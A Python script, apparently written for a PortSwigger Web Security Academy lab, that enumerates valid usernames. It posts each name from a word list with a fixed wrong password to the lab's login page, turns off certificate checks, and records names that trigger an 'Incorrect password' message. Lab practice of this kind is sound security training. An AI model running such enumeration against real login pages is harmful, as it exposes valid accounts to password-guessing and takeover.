import urllib.request, ssl, re, http.cookiejar, urllib.parse, json, sys
ctx = ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
url = 'https://0a6f0052049513ca81605cba006900e4.web-security-academy.net/'
lists = json.load(open(r'C:/Users/akunp/.cursor/projects/empty-window/trenches-playbook-bot/data/authtest_lists.json'))
users = lists['users']
start = int(sys.argv[1]) if len(sys.argv) > 1 else 0
batch = int(sys.argv[2]) if len(sys.argv) > 2 else 100
cj = http.cookiejar.CookieJar()
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))
diff = []
for u in users[start:start+batch]:
    data = urllib.parse.urlencode({'username': u, 'password': 'wrongpassword999'}).encode()
    try:
        r = op.open(url + 'login', data=data, timeout=30)
        body = r.read().decode()
    except urllib.error.HTTPError as e:
        body = e.read().decode()
    m = re.search(r'is-warning">([^<]+)</p>', body)
    msg = m.group(1).strip() if m else '?'
    if 'Incorrect password' in msg:
        diff.append(u)
        print("FOUND:", u, "→", msg)
json.dump(diff, open(r'C:/Users/akunp/.cursor/projects/empty-window/trenches-playbook-bot/data/authenum_diff_' + str(start) + '.json', 'w'))
print("done", start)
